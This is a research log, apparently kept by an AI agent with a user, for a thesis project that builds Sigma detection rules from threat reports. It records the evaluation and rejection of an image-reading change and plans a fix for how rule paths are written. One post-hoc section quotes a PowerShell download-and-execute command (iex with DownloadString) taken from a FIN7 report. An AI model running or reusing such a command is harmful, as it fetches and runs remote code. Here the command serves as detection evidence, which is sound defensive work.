  - **Fixed on the branch, tests first:** `json.loads(strict=False)` (`93136fb`); the pipeline's own escape repair,
    Change 37's (`247b1cd`). Unreadable answers are now kept whole, and `--reparse` reads them again without the model.
- **The 2 cut readings** reached the 12,288-token limit: the model repeating itself. Marked cut, not used, as the plan
  says.
- **The 1 failure** was the server's: "CUDA error: an illegal memory access was encountered". It failed the same way
  when read again. Ollama answered normally right after, with the next image read and the GPU idle. Not sent again;
   a fault on the lab's GPU, the user told.

**The final readings file** (`eval/results/image_readings_gate86_final.jsonl`, SHA-256 `d8df4a82caab08d3…`, kept local
like the saved pages; the runs record its hash):
- The pass's 253 entries that were read, missing or cut, unchanged.
- The 4 others read again (15:3x): 2 read; the GPU fault again; and 1 unreadable answer, read by `--reparse` from its
  kept answer.
- **In all:** 257 entries — read 246 (**134 technical**), missing 8, cut 2, failed 1.
- The technical readings cover 45 of the 86 cases (24 tuning).

**Step 1, the user's check, drawn:** `eval/reading_check.py` (on `main`; tests `tests/test_reading_check.py`, 5,
written before the tool's code, in the same step and not run against missing code first).
- **The pools:** read images of the 42 tuning cases: 72 technical, 79 skipped. Drawn with seed 0: 20 and 10.
- **The sample** (addresses only): `eval/results/image_reading_check_sample.json`, committed.
- **The sheet** (local; it holds copied text): `thesis/image_reading_check_2026-11-13.md`. Each item has its image's
  link, case, report page, caption, reading and the plan's questions.
- **The rule, as fixed:** no invented string; at least 16 of 20 all right; at most 1 of 10 skipped with detection
  text. `reading_check.py score` reads the user's answers.
- Suite on `main`: 1,335 pass.

**Next:** the user fills in the sheet; `score` reads it; on a pass, step 2 (the live check), then the session.

## 2026-11-13 — Correction to the reading-pass entry above

- The line on the GPU fault lost its tag in writing: it is `[DISCLOSE]`. It reads "`[DISCLOSE]` a fault on the lab's
  GPU", and the user is told in the reply of 2026-11-13.
- "The 4 others read again (15:3x)": the times, from the entries' own dates, are 15:35–15:36.

## 2026-11-13 — Change 56, step 1: the user's check of 30 readings passes (20 of 20 right, none invented, 1 of 10 skipped shows text)

**The sheet, before it was filled in:** rewritten from the committed sample (`--sample-in
eval/results/image_reading_check_sample.json`, unchanged), so the 30 items are the ones drawn before. The only change
is in `eval/reading_check.py` (`af27cc0`, tests first: 1 new, 1 extended; 6 in `tests/test_reading_check.py`): each
item shows its image above its reading, and still links it.

**Filled in by the user:** `thesis/image_reading_check_2026-11-13.md`, kept local (it holds copied text), SHA-256
`3cd16fc5643f4cd6…`. Scored with `.venv/bin/python eval/reading_check.py score` (`af27cc0`):
- answered 30, unanswered 0;
- **invented strings: 0** (rule: 0);
- **technical readings with every detection-relevant string right: 20 of 20** (rule: at least 16);
- **skipped images that show detection text: 1 of 10** (rule: at most 1); `passes: true`.
- The user's note on each of T1–T20: "very good". No notes on S1–S10.

**The one skipped image with detection text** (S3): case `f8e9aa1c` (DarkGate - Autoit3.EXE Execution Parameters),
`DarkGateVBSChain.png` from the Telekom report, 618 × 536, no caption. The reader answered "not technical" in 15
tokens. `[DISCLOSE]` For this case the image's text does not reach the pipeline. The rule allows 1 in 10; the check
gives no rate for the whole set (10 drawn of 79).

**What the check covers, and what it does not:** `[DISCLOSE]`
- One person's judgement, on 30 of the 151 read images of the tuning cases. No second reader.
- The confirmation set 2 cases' readings are not in the draw (the check stays on the 42, as the plan says).
- It checks copying, not whether a reading helps the rules: that is the session's measure.

**Next, as the plan orders them:**
- The harness side, on `main`, tests first: the saved readings reach the `--code` worker (`eval/old_code.py`).
- Step 2, the live check: 2 cases with the saved readings (`summarise` CITABLE, readings in the prompts, no refused
  prompt); one URL of the user's choice through the app with live reading (descriptive).
- Then the session.

## 2026-11-13 — Change 56, harness side: the saved image readings reach the `--code` worker (the user: "Yes, build it")

**Why:** both versions of a session run as `--code` checkouts (the session script, as in Change 62's session). Before
this, the readings had no way into the worker, so B would have read no image.

**What, on `main`** (tests first: 8 new in `tests/test_old_code.py`, all failing before the code):
- `eval/run_eval.py`:
  - `--image-readings FILE`, passed to the `--code` worker; the file and its SHA-256 are recorded in every row's
    config (`image_readings`).
  - `check_image_readings`: a run asked to replay readings starts only if the code says it replays that file (the
    worker's start-up answer). This checkout's own pipeline reads no image, so without `--code` the option stops at
    start.
  - `image_reading` added to the row's diagnosis fields: what each page's images gave, and which readings the PoC
    stage analysed.
  - A missing reading (`eval.old_code.MissingImageReading`) stops the run as an exception, so the case is not
    written.
- `eval/old_code.py`: `worker_command` (the worker's command, with `--image-readings`). The agent keeps what the
  worker says it replays and how many readings it holds. A reply marked `missing_image_reading` raises.
- `eval/old_code_worker.py`: `install_image_readings` puts the code's own `ReplayImageReader` on its page reader.
  - Without the option, the reader is set to none, so the eval never reads an image live, whatever `IMAGE_READING`
    says.
  - Code older than Change 56 given readings stops at start.
  - `handle` marks a reading the file lacks.

`[DESIGN]` **Why an exception, not a failed call:** `run_resilient` relaunches a run stopped at a failed call, up to 5
times. A missing reading would stop each relaunch at the same image, so it ends the run (status 1) instead.

**What runs in the worker is today's client** (as for every `--code` run). The branch's client differs only for a
request that carries an image (the vision model, the allowance, thinking off). A replay sends none, so its text
requests are the same. The branch's code imports only names `main`'s client has (checked by `grep`).

**Checked with real workers** (start-up only, no model call; the main checkout's vector store opened as in any run):
- the branch at `247b1cd` with `eval/results/image_readings_gate86_final.jsonl`: started and confirmed the file,
  257 readings;
- the same code without the option: started, no image read;
- older code (`SigmaAssistant-arms3/A-main`) given the file: refused at start ("cannot read images").

Suite on `main`: 1,344 pass. CH5 §5 (the evaluation's replaced inputs): item 4 added.

`[DISCLOSE]` **At the merge of Change 56:** the branch's own `eval/run_eval.py` replays readings in this process with
the code's `MissingImageReading`. `main`'s now does it through the worker with the harness's own. The merge has to
make them one; the conflict is expected and is resolved then, tests first.

**Next:** step 2, the live check. It needs the VPN and the Spark free, one request at a time:
- 2 cases with the saved readings on the branch through `--code` (`summarise` CITABLE, readings in the prompts, no
  refused prompt);
- one report URL of the user's choice through the app with live reading (descriptive).

## 2026-11-13 — Correction to the harness-side entry above

- "CH5 §5 (the evaluation's replaced inputs): item 4 added" names the section wrongly: item 4 is in **CH5 §5.5, The
  runner**, under "Core principle", in the list of the sources of non-determinism it replaces.

## 2026-11-13 — Change 56, step 2 (the live check): cases and URL chosen, plan fixed before the run (the user: "You pick one")

**Part 1, two cases with the saved readings** (main's harness at HEAD; B's code = `change56-image-reading` at
`247b1cd`, through `--code`):
- **The cases:** the two tuning cases with the most technical readings. They were ranked by technical readings, then
  by the readings' characters, from `eval/results/image_readings_gate86_final.jsonl`. They carry the most reading
  text, so the 30,000-token ceiling is tested where it is most at risk.
  - `05164d17`, ScreenConnect - SlashAndGrab Exploitation Indicators (Huntress): 8 images, 8 technical, 6,134
    characters.
  - `1d218616`, Potential NetWire RAT Activity - Registry (Unit 42): 8 images, 8 technical, 4,877 characters.
- **Command:**
  `eval/run_resilient.py -- --code ../SigmaAssistant-c56 --manifest <the two cases' manifest lines> --image-readings
  eval/results/image_readings_gate86_final.jsonl --no-web-enrich --arm c56_livecheck --out
  eval/results/c56_livecheck.jsonl`.
  The manifest is two lines copied from `eval/manifest.jsonl`, kept outside `eval/` (the frozen-corpus glob).
  Only qwen3-coder is asked: a replay sends no image request.
- **Pass if all four hold:**
  1. `summarise` CITABLE;
  2. no refused prompt;
  3. each row's `image_reading` places the case's technical readings (placed = technical, per page);
  4. the readings reach the prompts. Offline, each placed reading's text is in the page text the stages get (the
     branch's page reader on the saved page, with the same replay reader). In the run, the attack-vector and
     analysis prompts are larger than in the same case's text-only reference row (`c62pkg_B-c62.jsonl`, the closest
     version without images); this part is descriptive.
- What the PoC stage analysed (`reached_poc`) is reported, not judged.
- On a fail: diagnose, fix on the branch tests first, run the check again. The session waits.

**Part 2, one report through the app with live reading** (descriptive, used in no comparison):
- **The URL:** the DarkGate report, case `f8e9aa1c`: `https://github.security.telekom.com/2023/08/darkgate-loader.html`.
  - Its 8 images are on its own host, whose robots rules allow everything with no crawl delay. The Check Point report
    next in the ranking asks for 10 s between requests; the app's image fetches come faster.
  - It holds the check's one miss (`DarkGateVBSChain.png`: saved "not technical", the user saw detection text) and
    one of the pass's 2 cut readings (`DarkGateAU3.png`). The live run shows whether they repeat.
- **How:** the web app on the branch's code from the main checkout (its vector store and tokenizer), one request:
  - `IMAGE_READING=on`, `OLLAMA_VISION_MODEL` = qwen3.6:latest;
  - web search off (`OLLAMA_API_KEY` empty; the start-up line is read back);
  - the page and its images fetched live.
  - The app saves the run to the user's sessions file, as any app run does.
- **Recorded:**
  - total time, and time spent reading images;
  - image requests made;
  - the model switches (the Spark's loaded model before and after; the first text call's time after reading);
  - per image, the live reading against the saved one: the same verdict, the same text (`key`);
  - the two weak spots.

**Before each part:** the tunnel answers a real request, and the Spark has no other model loaded or request running.

## 2026-11-13 — Change 56, step 2, part 1: the offline half of criterion 4 holds (16 of 16 readings in the page text); the run waits for the Spark

**Check, offline, no model:**
- The branch's page reader (`247b1cd`, imported alone, `main` not on the path) ran on the two cases' saved pages,
  with the replay reader on the final readings file; a stand-in client fails on any model call, and none was made.
- **Placed** (each row's own record): ScreenConnect 8 found, 8 technical, 8 placed, 7,139 characters added; NetWire
  0 on its Fortinet page, 8/8/8 on its Unit 42 page, 6,103 added. Placed = technical on every page.
- **In the page text:** the opening 80 characters of each placed reading are in the stage's output, 8 of 8 in each
  case. The combined texts, 26,632 and 31,963 characters, are under the page reader's cap, so nothing was dropped.
- Script (local): `scratchpad/c56_placement_check.py`.

**The run:** not started. The tunnel answers, but the Spark has another lab user's model loaded, so it is not free
(the rule: nothing starts while someone else is on it).

## 2026-11-13 (evening) — Change 56, step 2, part 1 passes: two cases with the saved readings, CITABLE, nothing refused, every technical reading placed and in the prompts

**Run:** 18:39–18:46 EST (6.5 min), started after the Spark was free on two checks 60 s apart.
- Harness `main` at `5cb1a88`; B's code `change56-image-reading` at `247b1cd` through `--code`.
- The readings file is recorded in the config: `image_readings_gate86_final.jsonl`, SHA-256 `d8df4a82caab08d3…`.
- Rows: `eval/results/c56_livecheck.jsonl`. Only qwen3-coder was asked.

**The plan's four criteria (fixed in `dbcd06a`):**
1. `summarise`: **CITABLE**. Every gate passes: 0 failed calls, 0 errors, nothing cut at the limit.
2. **No refused prompt.** The largest prompt is 16,374 tokens, the NetWire attack-vector step; the ceiling is 30,000.
3. **Placed = technical on every page:** NetWire 8 of 8 on its Unit 42 page (its Fortinet page has none);
   ScreenConnect 8 of 8.
4. **In the prompts.** Offline: 16 of 16 (entry above). In the run, descriptive, against the same cases' text-only
   reference rows (`c62pkg_B-c62.jsonl`):

| Case | attack vector (tokens) | analysis (tokens) | characters added |
|---|---|---|---|
| NetWire `1d218616` | 13,198 → 16,374 | 13,912 → 15,405 | 6,103 |
| ScreenConnect `05164d17` | 10,800 → 13,761 | 10,059 → 12,427 | 7,139 |

**Seen, not judged (two cases are anecdotes; the session measures):**
- **The PoC stage ran in both cases** (one call each); it had made no call in the reference rows. Of the 8 readings
  in each case, 5 reached it (`reached_poc`): the readings gave it code to analyse.
- **NetWire was regenerated** (coverage, trigger `patterns`): 7 calls against 4. ScreenConnect was not regenerated.
- **Time:** 217 s against 125 s (NetWire, with the regeneration) and 171 s against 114 s. Each step's prompt is
  larger, and the PoC stage adds a call. `[UNMEASURED]` The session will be longer than the last one; its length is
  read from the session itself.
- **Rules:** 4 (reference 4) and 5 (reference 3); all run (S1r 2 of 2). The log source is not exact in either case,
  as in the reference rows (`process_creation` against `registry_add` and `file_event`).

**Next:** part 2, the DarkGate report through the app with live reading (descriptive). It needs the Spark free; it
loads qwen3.6 beside qwen3-coder.

## 2026-11-13 (evening) — Change 56, step 2, part 2: how it runs, amended before the run

`[DISCLOSE]` The plan (`dbcd06a`) said the web app. The app keeps no record of each call, so it cannot give the time
spent reading images, or the first text call's time after the switch, both of which the plan records.
- **So the run makes the app's own call** from a script on the branch's code: `SigmaAgent().analyze_attack(url)`,
  which is what `/analyze` calls. The process records every call (`TELEMETRY`).
- Same settings as planned: `IMAGE_READING=on`, `OLLAMA_VISION_MODEL=qwen3.6:latest`, web search off (`OLLAMA_API_KEY`
  empty, read back from the client), the main checkout's vector store; the page, its images and any PoC link fetched
  live.
- The script wraps the live reader's `read` only to keep each reading's text. It changes nothing the pipeline gets.
- The user's sessions file is not written (the app's `/analyze` would add the run to it).
- The Spark's loaded models are read every 2 s during the run (`/api/ps`, our two models by name, others only
  counted), for the model switches.

## 2026-11-13 (evening) — Change 56, step 2, part 2: the DarkGate report with live reading — 8 of 8 live readings as saved; both weak spots repeat; 7.4 min, of which one cut image 2.9 min

**Run:** 19:05–19:13 EST, the Spark free (guard). The app's own call (`analyze_attack`) on the branch at `247b1cd`, as
amended (`bc43758`):
- qwen3-coder:30b for text, qwen3.6:latest for images; web search off (read back from the client).
- The page and its 8 images fetched live from the report's host.
- Output (local): `scratchpad/c56_app_darkgate.json`: readings, calls, the image record, the rules.

**Live against saved, per image** (the saved readings are from the reading pass on 2026-11-13):
- **The same verdict on 8 of 8.** For the 4 technical readings the text is identical (the same `key`, the same length:
  1,559, 2,402, 1,033 and 1,158 characters).
- **The check's miss repeats:** `DarkGateVBSChain.png` is again "not technical", in 15 tokens.
- **The cut repeats:** `DarkGateAU3.png` again reaches the 12,288-token limit, in 173 s.
- `[DISCLOSE]` One report: this is not a measure of how repeatable reading is. It shows only that live reading, thinking
  off, gave the pass's readings here. Text generation at T=0 is not repeatable on the Spark (CH7 67).

**Time:** 444.9 s in all (7.4 min).
- **Image reading: 8 requests, 236.3 s.** 173.3 s of that is the one cut image; the other 7 took 63.0 s in all
  (0.7–25.3 s each).
- **Text: 7 calls, 202.8 s.** PoC stage, attack vector, analysis, then generation and review twice (one regeneration).
- **The largest prompt** is the analysis step's, 15,188 tokens; none refused, none cut.
- `[DISCLOSE]` In the app, one image whose reading runs to the output limit costs about 3 minutes. The plan has no
  limit of its own for image reading: it uses the client's output limit (12,288).

**The model switches** (the Spark's loaded models every 2 s):
- qwen3.6 loaded at 19:05:50 and stayed through the 8 readings.
- At 19:09:43 neither of our models was loaded; at 19:09:50 qwen3-coder was. **One switch each way**, about 7 s for the
  switch back. The first text call (PoC stage) took 24.9 s, including that load.
- The two models were never loaded together: the lab's two-model setting is still not in effect (entry of the reading
  pass).

**The page record:** 8 found, 7 read, 4 technical, 4 placed, 6,460 characters added; 3 readings reached the PoC
stage. 5 rules in the answer. Not scored: the plan keeps this run descriptive.

**Step 2 is done.** Part 1 passed its rule (`0337c96`); part 2 is descriptive.

**Before the session, still to do (as the plan orders):**
- The image cases, fixed from the readings before the run: the cases with at least one technical reading.
- The tool for the primary measure (image-only expert values, on `web_effect.py`'s functions), tests first.
- B = A + Change 56 holds. The branch's merge base with `main` has no later change under `backend/` on `main`.

## 2026-11-13 (evening) — Change 56: the primary-measure tool built and the image cases fixed before the session — only 3 image cases have an image-only expert value, so the A/B cannot show the mechanism (the plan's own rule)

**Built, on `main`** (the user: "Yes, build them"; tests first, 8 in `tests/test_image_effect.py`, all failing before
the code): `eval/image_effect.py`.
- **`fix`, before any run, no model.**
  - The image cases: the session's 86 cases with at least one usable technical reading (read, marked technical,
    not blank). This is Change 56's `usable`, written out because `main` cannot import the branch's module.
  - Each case's image-only expert values: the expert rule's detection values, at least 6 characters, that the page
    text lacks and a reading holds. These are `eval/web_effect.py`'s definitions: `grounded` on the page text as
    `main`'s page reader gives it, with the PoC bodies; `normalise_value`; filter selections skipped.
- **`compare`, after the run.**
  - The primary: per version, image cases whose first rule has an image-only expert value (`value_matches`), paired,
    exact McNemar (`compare_runs.mcnemar`); any rule descriptive.
  - "Can show the mechanism" when at least 5 image cases have any such value.
  - Descriptive, from B's rows: placed, characters added, reached the PoC stage, time per case.
- **Dry run** on Change 62's two text-only versions (`c62pkg_A-main`, `c62pkg_B-c62`): it reads real rows.
  - 24 image cases paired; the 21 of confirmation set 2 named as not in both.
  - 0 found in either version, as expected without images.
- The fixed file records paths relative to the checkout. A first write held an absolute local path; it was
  rewritten before any commit.
- Suite on `main`: 1,352 pass.

**The image cases, fixed** (`eval/results/image_cases_gate86.json`, committed with this entry; readings SHA-256
`d8df4a82caab08d3…`):
- **45 image cases** of the 86 (tuning 24, confirmation set 2 21), holding 1 to 8 technical readings each.
- **Only 3 have an image-only expert value, 6 values in all:**
  - `05164d17` ScreenConnect (tuning): two `C:\Windows\Help\Help\` file paths;
  - `0e9e6c63` Rorschach (confirmation set 2): `11111111`, `\wevtutil.exe`;
  - `4e19528a` POWERTRASH (confirmation set 2): `::frombase64string`, `io.memorystream`.
- **Why so few** (descriptive): in the 45 image cases the expert rules hold 279 values; 55 are under 6 characters (not
  judged); 113 are not in the page text, in 36 cases. 6 of the 113 are in a reading.

**By the plan's rule** (2026-11-09, unchanged by the 2026-11-12 update): "If fewer than 5 image cases have any
image-only expert value, the A/B cannot show the mechanism: it is reported as descriptive, nothing is claimed, and the
user decides on design grounds (as with Change 51)." 3 < 5: this holds before any run.
- **Anecdote, not a measure:** in the live check, ScreenConnect's rules (`c56_livecheck.jsonl`) used neither of its
  two image-only values. Neither did the text-only reference.

**What this leaves open, for the user to decide (proposed, not decided):**
1. **The session as planned:** 86 cases, two versions. The primary is reported as descriptive; the no-harm gates
   (S1, S1r, S3u, S5u, refused prompts, failed calls) still apply. As with Change 51, a screening run checked for
   harm before the design decision.
2. **The same, on the 45 image cases only.** On the other 41, B's input is identical to A's: on the 378 saved pages
   the page text was identical with reading off, and again when every image's reading is not technical
   (`4c035a3`). Their rows could differ only by run-to-run noise (CH7 67). About half the time. This changes the
   plan's case set, so it is the user's decision, logged before the run.
3. **A decision on design grounds now,** without a harm check. The weakest: no measured "no harm".
- `[UNMEASURED]` The session's length: from the two live-check cases, B is about 50% slower per case.

CH6 6.5q added.

## 2026-11-13 (night) — Change 56's session on the 45 image cases: plan fixed before the run (the user: "Run the 45 image cases")

**The change to the plan, the user's decision** (option 2 of the entry above): the session runs on the **45 image
cases**, not the 86.
- They were fixed before any run in `eval/results/image_cases_gate86.json` (`7e11876`).
- Why: on the other 41, B's input is identical to A's (the page text was identical on all 378 saved pages with
  reading off, and when no reading is technical: `4c035a3`). Their rows could differ only by run-to-run noise.
- Everything else is as fixed on 2026-11-09 and 2026-11-12.

**The cases:** `eval/c56/session_manifest.jsonl` (committed with this entry).
- The 45 cases' lines are copied unchanged from `eval/manifest.jsonl` (24 tuning) and `eval/manifest_confirm2.jsonl`
  (21 confirmation set 2).
- In case-id order, as in the fixed file, so the two sets are mixed through the run.
- `load_cases` with `--scope windows-linux` keeps all 45.

**The versions** (each in its own checkout, fixed at its commit for the whole run):
- **A** = `main` at `7e11876` (`../SigmaAssistant-arms4/A-main`), reading off.
- **B** = `change56-image-reading` at `247b1cd` (`../SigmaAssistant-arms4/B-c56`), with `--image-readings
  eval/results/image_readings_gate86_final.jsonl` (SHA-256 `d8df4a82…`). No image request is sent.
- Under `backend/`, B differs from A by Change 56's 6 files only (452 lines added, 31 removed): the same diff as
  the branch against its merge base.
- **The harness:** the main checkout at this entry's commit, both versions through `--code`; tokenizer linked in
  each checkout.
- During the run: no branch switch in the main checkout, no edit to a file the harness imports, `data/chroma_db`
  untouched.

**How:** two versions interleaved one case at a time, rotating which goes first; one request at a time; each through
`eval/run_resilient.py` with `--no-web-enrich`.
- Started detached (`nohup caffeinate -i`) once the Spark is free.
- Outputs `eval/results/c56img_{A-main,B-c56}.jsonl`; log `../SigmaAssistant-arms4/session.log`.
- **Nothing is read before both versions are done.**

**Measures, on the 45:**
- **Primary, descriptive by the plan's rule** (3 image cases with an image-only expert value, fewer than 5):
  `eval/image_effect.py compare --fixed eval/results/image_cases_gate86.json`. It reports per version the image
  cases whose first rule has an image-only expert value, exact McNemar, any rule. Nothing is claimed from it.
- **No harm** (the gate; both versions CITABLE first):
  - S3u and S5u: `compare_arms.py` (paired bootstrap, 10,000 resamples, seed 0). Harm = B lower with its 95% CI
    entirely below 0.
  - S1 and S1r: paired exact McNemar, from `compare_runs.py`'s functions. Harm = B lower with p < 0.05.
  - B has no more refused prompts or failed calls than A (`summarise`).
  - **A failed gate is rerun once** (both versions, the same 45 cases) before it counts as harm. Each result is
    read beside the same-code spread (CH7 67).
- **Descriptive:** readings placed, characters added, readings that reached the PoC stage, time per case
  (`image_effect.py`), and the rules per case.

**Decision:** the user's, on design grounds, with the gate's result (as with Change 51).
- `[UNMEASURED]` Length: in the live check B took about 50% longer per case than the text-only reference.

## 2026-11-13 (night) — Change 56's session started

- **Started** at 20:46:51 EST, detached (`nohup caffeinate -i …/SigmaAssistant-arms4/run_session.sh`), as planned in
  `a03ed33`.
- **Before the start:**
  - the Spark had no other model loaded; the tunnel answered; the laptop was on power;
  - `eval/preflight.py` passed (tunnel, model, context 131,072, tests 1,352, smoke CITABLE).
- **Harness** `a03ed33`; A `7e11876`; B `247b1cd` with the saved readings.
- **A fix to the script before the start:** macOS's `/bin/bash` 3.2 treats an empty array as unbound under `set -u`,
  so A's command would have failed. It now expands B's `--image-readings` only when set. The commands of the first
  two blocks were printed and checked: A has no readings option, B has it, and the first version rotates.
- Nothing is read before both versions are done.

## 2026-11-14 (early morning) — Change 56's session: the result (plan `a03ed33`)

**The run:** finished at 01:16:03 EST (4 h 29 min); 45 of 45 cases in each version; 0 failed calls, 0 relaunches;
web search off (every enrichment returned 0 sources). `summarise`: **both versions CITABLE** (all 7 gates pass).
Rows `eval/results/c56img_{A-main,B-c56}.jsonl` (local, not committed). No code changed.

**No-harm gates, as fixed: all pass by their rules, so no rerun.**
- **S3u:** A 0.422, B 0.378; B − A −0.044, 95% CI [−0.111, 0.000] (`compare_arms.py`).
  - The upper bound is exactly 0 (`compare_arms.compare`), so the CI is not entirely below 0 and the gate passes by
    its letter, at its edge.
  - 2 cases right in A and wrong in B (`ad7085ac`; `de1bd0b6`, contamination-flagged), none the other way. With no
    case in B's favour, no resample can be above 0.
  - Beside CH7 67: the same code twice gave 2 S3u flips (0.405 both times), so 2 flips is within the no-change
    spread; here both go against B.
- **S5u:** A 0.283, B 0.242; −0.041, CI [−0.110, +0.021]. Passes.
- **S1 and S1r:** A 45, B 43 of 45; 2 only A, 0 only B; exact McNemar p = 0.500 (`compare_runs.py`; S1r from its
  `metric_value`). Passes.
- **Refused prompts and failed calls:** A 0 and 0 of 231 calls; B 0 and 0 of 257. Passes.

**Primary, descriptive by the plan's rule (3 cases with an image-only expert value, fewer than 5; nothing claimed):**
`eval/image_effect.py compare` (output `eval/results/c56img_image_effect.json`, local).
- First rule with an image-only expert value: A 0 of 45, B 0 of 45 (McNemar p = 1).
- Any rule: A 0, B 1 (`0e9e6c63` Rorschach, `\wevtutil.exe`).
- Of the 6 image-only expert values, the first rules of both versions hold none.

**Descriptive:**
- From B's rows: 163 readings placed; characters added per case, median 2,243; 124 readings reached the PoC stage.
- Time per case: median A 154 s, B 174 s; mean +17.1 s, CI [−1.8, +36.6].
- Tokens per case: +4,953, CI [+1,355, +8,799] (`compare_runs.py`).
- Rules per case: 5.62 vs 5.11, CI [−1.76, +0.56].
- Not in the plan's measures, so not claimed: S4 +0.072, CI [−0.016, +0.166]; the analysis lists a gold technique
  +0.061, CI [0.000, +0.152].

**Post-hoc: B's two first rules that do not parse** `[MEASURED, post-hoc]` (a reading of the saved rows; no
committed tool):
- **One event, not two:** both cases are the two expert rules of one report (WithSecure on FIN7 and Veeam:
  `4e19528a`, `a88d9f45`).
- **The reading was right:** it placed one image's command, `powershell.exe -ex bypass -Command "iex ((New-Object
  Net.WebClient).DownloadString('http://….ps1'))"`. The page's saved text has no `DownloadString`.
- **The writer quoted it wrongly:** B's first rule copies the command into single-quoted YAML values without
  doubling the inner quote (`- '.ps1'))'`), which YAML cannot parse. A's rules for both cases parse.
- **The pipeline shipped a rule its own validator marks invalid.** The row's `validation_issues` holds "Invalid
  YAML syntax" as an error on rule[0]. The one regeneration (for coverage in one case, for validation in the other)
  left it broken, and it was still delivered first.
- **That behaviour is main's,** and Change 56 brought in text that triggers it. Not fixed here (one change at a
  time). `[DISCLOSE]` It is a finding about the pipeline: a rule that fails its own validation can be
  delivered as the first rule.

**Where it stands:** every gate passes by its rule. S3u is at its edge, and S3u and S1 both move against B only. The
image values the measure counts did not reach a first rule in either version. Not merged. The decision is the
user's, on design grounds (as with Change 51).

## 2026-11-14 — Change 56 kept unmerged (the user: "Keep it unmerged")

**The decision, on design grounds** (as the plan fixed, `a03ed33`), the user accepting the recommendation given with
the result (`c53223e`):
- **The reader works:** on the user's check of 30 readings, nothing was invented and 20 of 20 technical readings were
  fully right (CH7 68).
- **But the images rarely hold what the expert rules need:** 6 of the 113 missing expert values, in 3 cases (CH6
  6.5q).
- **And the A/B found no gain:** no first rule in either version holds an image-only expert value (0 and 0 of 45).
  Every no-harm gate passed, but S3u was at its edge and S3u and S1 moved against B only.
- **Cost:** a median 20 s and about 5,000 tokens more per case; in the app, a cut image costs about 3 minutes.
- **Merging would need more work:** the branch's direct-mode replay in `run_eval.py` would have to be unified with
  main's `--code` worker approach (`[DISCLOSE]` of 2026-11-13).

**What stays where:**
- The branch `change56-image-reading` stays at `247b1cd`, unmerged; its folder `../SigmaAssistant-c56` stays until
  the user decides on it.
- Main keeps the measuring tools: `--image-readings` in `run_eval.py` and the worker (`87db2a4`), and
  `eval/image_effect.py` with its fixed cases (`7e11876`). Without the option, no image is read.
- The saved readings stay local (`eval/results/image_readings_gate86*.jsonl`), as do the session's rows.
- The app reads no article images. An image the user uploads is still transcribed by main's older path
  (`stage_preprocess._transcribe_image`), which Change 56 does not touch.

**For the thesis:** a measured negative result. It was built and checked, the reader was accurate, the run found no
gain, and so it was not kept. CH6 6.5q and the action plan are updated.

**Open, not part of this change:** CH7 69 (a rule that fails the pipeline's own validation can be delivered first)
is main's behaviour and a candidate for its own change.

## 2026-11-14 — Correction to the entry above ("Change 56 kept unmerged")

- That entry says main's path for an uploaded image (`stage_preprocess._transcribe_image`) is one "which Change 56
  does not touch". **That is wrong.**
- On the branch, Change 56 rewrote `prompts.IMAGE_TRANSCRIPTION`, which this path uses too (`247b1cd`:
  `stage_preprocess.py:292`, `images.py:263`).
- Main is unchanged, because the branch is not merged: an uploaded image is transcribed with main's original prompt.

## 2026-11-14 — Change 64 planned (the user: "Yes, plan it"): the rule writer keeps a path as the report gives it, and its Mimikatz example becomes a skeleton with placeholders; not built

**Why.**
- **The hand-off measure** on the last tuning run of today's backend (`c62pkg_B-c62.jsonl`, `eval/handoff_funnel.py`,
  run again today): of the 87 expert values the reports hold, 23 are not given to the rule writer, **31 are given
  and not written**, 32 are in a final rule.
- **Read today on that run: ad hoc, tuning cases only, not cited** (the committed measure is step 1 below):
  - The writer is given 812 evidence items in the 42 cases (median 15.5 a case); 346 are in a final rule.
  - 115 items are paths with a folder. 21 are in a final rule in full, **22 are in a rule cut down to the file
    name** (in 10 of the 42 cases), 72 are in no rule. So when the writer uses a path, it cuts it about half the
    time.
  - **Of the 31 expert values given and not written, 9 are such cut paths.** The report and the expert have
    `c:\windows\temp\svchost.exe`; our rule has `TargetFilename|endswith: '\svchost.exe'`. The expert has
    `\manageengine\supportcenterplus\bin\msiexec.exe`; ours has `\msiexec.exe`.
  - The writer's notes call these items "used in Rule 2". That is true of the file name and not of the path. (I
    first read these notes as false claims; the rules showed otherwise.)
- **Why it matters beyond agreement:** a rule on the file name alone also matches the legitimate program or file
  of that name. The folder is what makes the string specific.
- **Today's prompt, re-read in full:** nothing tells the writer how to write a value from a path. The only rule it
  shows is the Mimikatz example, whose path values are all file names (`'\\lsass.exe'`, `'\\mimikatz.exe'`), and
  the format note shows `'\\lsass.exe'` again. Audit finding D9 (2026-11-09) said the rules look like that example;
  that was read, not measured.

**The change** (under `backend/`: `prompts.RULE_GENERATION` only; final wording fixed in the tests before any run):
1. **Instruction 3 gains a part on paths.**
   - When an evidence item is a file or registry path, the rule matches it with its folders. The drive letter may
     be left out.
   - A part the report shows is different on each machine (a user name, a random name) may be left out; the rest
     stays.
   - The file name alone is not enough, because it also matches every legitimate file of that name. A path is cut
     to its file name only when the report says the folder varies, and the rule's description then says so.
2. **The few-shot example is replaced by a skeleton with placeholders only,** as Changes 39 and 44 did for the
   attack-vector and review prompts. It keeps the whole shape of a rule (heading, YAML keys, lists, `### Notes`),
   and its path value shows folders (`'\\<folder>\\<folder>\\<file name>'`). No real program, tool or malware name.
3. **The format note's `'\\lsass.exe'`** becomes the same placeholder path.
- No new model call; no code in the pipeline decides anything; nothing is repaired in code.
- `[DISCLOSE]` Two things change in one prompt (the instruction and the example). The run cannot say which of the
  two carries an effect.

**Not changed:** the evidence list and how it is built, the attack-vector stage, the analysis, the footprint and
instruction 2b, the retrieved context and its place, the coverage check and the regeneration, review, the
temperatures.

**Step 1, before the build: the measure, on `main`** (tests first, offline, new file `eval/path_use.py`).
Definitions, fixed now:
- **A path item:** an evidence item given to the writer (`evidence_list.given` in the row) whose string, read as
  `indicator_use` reads it (lower case, a doubled backslash as one):
  - has no `://` and no `[.]`;
  - begins with a drive letter and `:\`, with `\`, with `/` or with `%`;
  - has at least two parts when split at `\` and `/`.
- **Its state, against the final rules** (`rules_yaml`; exclusions skipped, as in `indicator_use`):
  - **kept:** `indicator_use`'s matching (a rule value contains it, or is inside it and at least half as long);
  - **cut to the file name:** not kept, and a rule value with its leading `\` or `/` removed equals the item's last
    part;
  - **in no rule:** neither.
- A command line that begins with a path counts as a path item whose last part is rarely a rule value. That is
  noise, the same for both versions; disclosed.
- **First readings, before any run:** the tuning run above (a citable baseline replacing the ad hoc counts), and
  the measure's no-change spread from saved runs of one backend. Which pairs qualify is checked with `git diff`
  and logged before the session.

**Measures for the session, fixed now.**
